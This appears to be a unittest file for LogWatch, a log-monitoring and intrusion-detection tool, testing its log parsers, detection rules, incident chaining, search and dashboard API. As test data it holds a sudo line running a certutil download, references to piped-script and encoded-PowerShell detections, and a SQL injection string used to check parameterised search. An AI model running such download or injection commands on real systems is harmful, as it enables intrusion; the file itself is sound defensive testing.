"""LogWatch: parsing each source into the common format, the rules (and staying quiet on ordinary activity),
incidents and attack chains, search, reading logs incrementally, the dashboard API and the CLI."""
import json
import sys
import tempfile
import threading
import unittest
import urllib.request
from http.server import ThreadingHTTPServer
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from logwatch import lab, parsers, rules  # noqa: E402
from logwatch.__main__ import main  # noqa: E402
from logwatch.monitor import Monitor  # noqa: E402
from logwatch.search import build  # noqa: E402
from logwatch.server import handler_for  # noqa: E402
from logwatch.store import Store  # noqa: E402


class ParserTest(unittest.TestCase):
    def test_linux_lines(self):
        e = parsers.linux_line("Dec 20 09:00:11 web1 sshd[1400]: Failed password for invalid user admin from 203.0.113.70 port 41100 ssh2", 2026)
        self.assertEqual((e.at, e.host, e.kind, e.user, e.ip), ("2026-12-20T09:00:11+00:00", "web1", "auth_failure", "admin", "203.0.113.70"))
        e = parsers.linux_line("2026-12-20T09:00:11.5+01:00 web1 sshd[1]: Accepted publickey for alice from 10.0.0.20 port 1 ssh2", 2026)
        self.assertEqual((e.at, e.kind), ("2026-12-20T08:00:11+00:00", "auth_success"))
        e = parsers.linux_line("Dec 20 09:19:10 web1 sudo:   deploy : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/bin/ls -la", 2026)
        self.assertEqual((e.kind, e.user, e.details["as"], e.details["commandLine"]), ("privilege", "deploy", "root", "/bin/ls -la"))
        e = parsers.linux_line("Dec 20 09:18:30 web1 usermod[1612]: add 'backup2' to group 'sudo'", 2026)
        self.assertEqual((e.kind, e.user, e.details["admin"], e.severity), ("group_added", "backup2", True, "high"))
        e = parsers.linux_line("Dec 20 10:00:00 web1 su[9]: pam_unix(su:session): session opened for user root(uid=0) by alice(uid=1000)", 2026)
        self.assertEqual((e.kind, e.user, e.details["as"]), ("privilege", "alice", "root"))
        self.assertIsNone(parsers.linux_line("Dec 20 10:00:00 web1 kernel: eth0 link up", 2026))

    def test_windows_xml(self):
        events = parsers.windows_xml(lab.security_xml())
        kinds = [e.kind for e in events]
        self.assertNotIn("FRONTDESK$", [e.user for e in events])  # the computer's own sign-ins are left out
        fail = events[kinds.index("auth_failure")]
        self.assertEqual((fail.at, fail.host, fail.user, fail.ip, fail.details["logonType"], fail.details["reason"]),
                         ("2026-12-20T09:20:00+00:00", "FRONTDESK", "maria", "198.51.100.44", "Remote Desktop", "wrong password"))
        grp = events[kinds.index("group_added")]
        self.assertEqual((grp.user, grp.details["group"], grp.details["admin"]), ("support", "Administrators", True))
        cleared = events[kinds.index("log_cleared")]
        self.assertEqual(cleared.user, "maria")
        self.assertEqual(events[kinds.index("service_installed")].details["image"], "C:\\Users\\Public\\upd.exe")

    def test_windows_json_from_powershell(self):
        text = json.dumps([{"Id": 4625, "TimeCreated": "/Date(1797758400000)/", "MachineName": "PC1.parish.local",
                            "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tjohn\n\nLogon Type:\t\t\t3\n\nNetwork Information:\n\tSource Network Address:\t198.51.100.50"}])
        e = parsers.windows_json(text)[0]
        self.assertEqual((e.host, e.kind, e.user, e.ip, e.at), ("PC1", "auth_failure", "john", "198.51.100.50", "2026-12-20T09:20:00+00:00"))

    def test_web_and_format_detection(self):
        fmt, events = parsers.parse_text(lab.access_log())
        self.assertEqual(fmt, "web")
        self.assertEqual(sum(e.kind == "auth_failure" for e in events), 8)
        e = parsers.web_line('198.51.100.9 - - [20/Dec/2026:09:00:01 +0000] "POST /login HTTP/1.1" 401 10 "-" "x"')
        self.assertEqual((e.kind, e.ip, e.details["status"]), ("auth_failure", "198.51.100.9", 401))
        self.assertEqual(parsers.parse_text(lab.security_xml())[0], "windows-xml")
        self.assertEqual(parsers.parse_text(lab.auth_log(), 2026)[0], "linux")


class RulesTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.m = Monitor(Store(str(Path(self.tmp.name) / "lw.db")))
        for f in lab.make(Path(self.tmp.name) / "logs"):
            self.m.ingest(f, 2026)
        self.added = self.m.analyze()

    def tearDown(self):
        self.m.s.close()
        self.tmp.cleanup()

    def test_rules_on_the_lab(self):
        by = {}
        for a in self.added:
            by.setdefault(a["rule"], []).append(a)
        self.assertEqual(set(by), {"LW001", "LW002", "LW003", "LW004", "LW005", "LW006", "LW007", "LW008"})
        self.assertIn("6 failures from 203.0.113.71", by["LW002"][0]["title"])
        self.assertIn("6 different accounts", by["LW003"][0]["detail"])
        self.assertTrue(all(a["severity"] == "high" for a in by["LW004"]))  # both new accounts were made admins straight away
        self.assertEqual({a["title"].split(": ", 1)[1] for a in by["LW007"]}, {"a script downloaded straight into a shell", "PowerShell with an encoded (hidden) command"})
        self.assertIn("temporary or user folder", by["LW006"][0]["title"])

    def test_incidents_and_the_attack_chain(self):
        inc = {i["title"].split(":")[0]: i for i in self.m.status()["incidents"]}
        web1 = inc["Possible break-in on web1"]
        self.assertEqual((web1["severity"], web1["chain"]), ("critical", 1))
        self.assertTrue({"LW002", "LW004", "LW007"} <= set(web1["rules"]))
        detail = self.m.incident(web1["id"])
        self.assertEqual(detail["timeline"][-1]["kind"], "privilege")
        self.assertGreaterEqual(len(detail["timeline"]), 10)
        front = next(i for i in self.m.status()["incidents"] if "FRONTDESK" in i["title"])
        self.assertEqual(front["severity"], "high")  # bad signs, but no sign of how they got in: not raised to critical

    def test_reading_again_adds_nothing_and_closed_incidents_reopen_on_new_alerts(self):
        self.assertEqual(self.m.analyze(), [])
        web1 = next(i for i in self.m.status()["incidents"] if i["chain"])
        self.m.close_incident(web1["id"], "rebuilt the server")
        self.assertEqual(self.m.s.q("SELECT status FROM incidents WHERE id = ?", web1["id"])[0]["status"], "closed")
        log = Path(self.tmp.name) / "logs" / "auth.log"
        with open(log, "a", encoding="utf-8") as f:
            f.write("Dec 20 09:30:00 web1 sudo:   deploy : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/certutil -urlcache -f http://x\n")
        self.assertEqual(self.m.ingest(log, 2026)["new"], 1)
        self.assertEqual(len(self.m.analyze()), 1)
        self.assertEqual(self.m.s.q("SELECT status FROM incidents WHERE id = ?", web1["id"])[0]["status"], "open")

    def test_quiet_on_ordinary_activity(self):
        ordinary = [e for e in parsers.parse_text(lab.auth_log(), 2026)[1] if "203.0.113" not in e.raw and "backup2" not in e.raw and "x.sh" not in e.raw]
        rows = [dict(e.as_dict(), id=i) for i, e in enumerate(ordinary)]
        self.assertEqual(rules.check(rows), [])

    def test_search(self):
        self.assertEqual(len(self.m.search("user:deploy kind:auth_failure")), 6)
        self.assertEqual(len(self.m.search('"invalid user"')), 6)
        self.assertTrue(all(e["severity"] in ("high", "critical") for e in self.m.search("severity:high+")))
        self.assertEqual(self.m.search("host:FRONTDESK until:2026-12-19"), [])
        self.assertEqual(len(self.m.search("host:frontdesk since:2026-12-20T10:00:00Z")), 6)
        sql, args = build("user:x' OR 1=1 --")
        self.assertIn("x'", args)
        self.assertNotIn("OR 1=1", sql)

    def test_dashboard_api(self):
        srv = ThreadingHTTPServer(("127.0.0.1", 0), handler_for(str(Path(self.tmp.name) / "lw.db")))
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        base = f"http://127.0.0.1:{srv.server_address[1]}"
        try:
            st = json.load(urllib.request.urlopen(base + "/api/status"))
            self.assertGreater(st["open"], 0)
            iid = st["incidents"][0]["id"]
            with self.assertRaises(urllib.error.HTTPError):
                urllib.request.urlopen(urllib.request.Request(f"{base}/api/incidents/{iid}/close", data=b"{}", method="POST"))
            urllib.request.urlopen(urllib.request.Request(f"{base}/api/incidents/{iid}/close", data=b'{"note": "done"}', method="POST", headers={"X-LogWatch": "1"}))
            self.assertEqual(json.load(urllib.request.urlopen(f"{base}/api/incidents/{iid}"))["status"], "closed")
            self.assertEqual(len(json.load(urllib.request.urlopen(base + "/api/search?q=user%3Amaria"))), 11)
        finally:
            srv.shutdown()
            srv.server_close()


class IncrementalTest(unittest.TestCase):
    def test_line_logs_are_read_from_where_they_stopped(self):
        with tempfile.TemporaryDirectory() as d:
            m = Monitor(Store(str(Path(d) / "x.db")))
            log = Path(d) / "auth.log"
            log.write_text("Dec 20 09:00:00 web1 sshd[1]: Failed password for bob from 198.51.100.1 port 1 ssh2\nDec 20 09:00:01 web1 sshd[1]: Failed pass", encoding="utf-8")
            self.assertEqual(m.ingest(log, 2026)["parsed"], 1)
            with open(log, "a", encoding="utf-8") as f:
                f.write("word for bob from 198.51.100.1 port 2 ssh2\n")
            self.assertEqual(m.ingest(log, 2026)["parsed"], 1)  # the half line, now whole
            log.write_text("Dec 21 09:00:00 web1 sshd[1]: Failed password for eve from 198.51.100.2 port 1 ssh2\n", encoding="utf-8")
            self.assertEqual(m.ingest(log, 2026)["parsed"], 1)  # replaced by a smaller file: read from the start
            m.s.close()

    def test_cli(self):
        with tempfile.TemporaryDirectory() as d:
            db = ["--db", str(Path(d) / "c.db")]
            self.assertEqual(main(["lab", str(Path(d) / "logs")]), 0)
            self.assertEqual(main(db + ["ingest", str(Path(d) / "logs" / "auth.log"), "--year", "2026"]), 2)
            (Path(d) / "bad.xml").write_text("<Event><System>", encoding="utf-8")
            self.assertEqual(main(db + ["ingest", str(Path(d) / "bad.xml")]), 1)


if __name__ == "__main__":
    unittest.main()
